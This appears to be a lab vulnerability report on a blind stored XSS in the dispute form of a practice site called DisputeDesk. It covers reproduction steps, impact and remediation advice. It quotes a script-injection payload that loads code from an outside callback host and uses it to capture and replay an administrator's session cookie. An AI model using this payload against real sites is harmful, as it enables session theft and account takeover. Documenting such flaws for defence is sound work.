## Blind XSS - DisputeDesk Dispute Resolution

## Description
**Affected URL:** `https://disputedesk.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Start a Dispute" feature of the application. User input submitted through the dispute fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted dispute in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the dispute data and executes in the administrator's browser context, with the administrator's session privileges, when the dispute is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://disputedesk.pwnedbox.site/` and navigate to the "Start a Dispute" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the dispute submission form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted dispute and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the dispute form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="959" height="481" alt="image" src="https://github.com/user-attachments/assets/9bd76623-5689-4474-a010-82ee82ee55a1" />
<img width="946" height="521" alt="image" src="https://github.com/user-attachments/assets/ab86b3a9-354f-4154-9ba3-04019a00534c" />
<img width="958" height="428" alt="image" src="https://github.com/user-attachments/assets/832a9ce0-fe4b-4d61-9473-5062f5f05550" />

Step 2: Log in to the admin panel, open the submitted dispute, and inspect the source code.

<img width="710" height="458" alt="image" src="https://github.com/user-attachments/assets/e9c859ec-c8a4-4f40-a61a-70e15e205578" />
<img width="712" height="443" alt="image" src="https://github.com/user-attachments/assets/3cf98672-252b-4f6a-a1c5-bc0acb0705b0" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.


Use the captured cookie to access the admin account.


**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all dispute fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
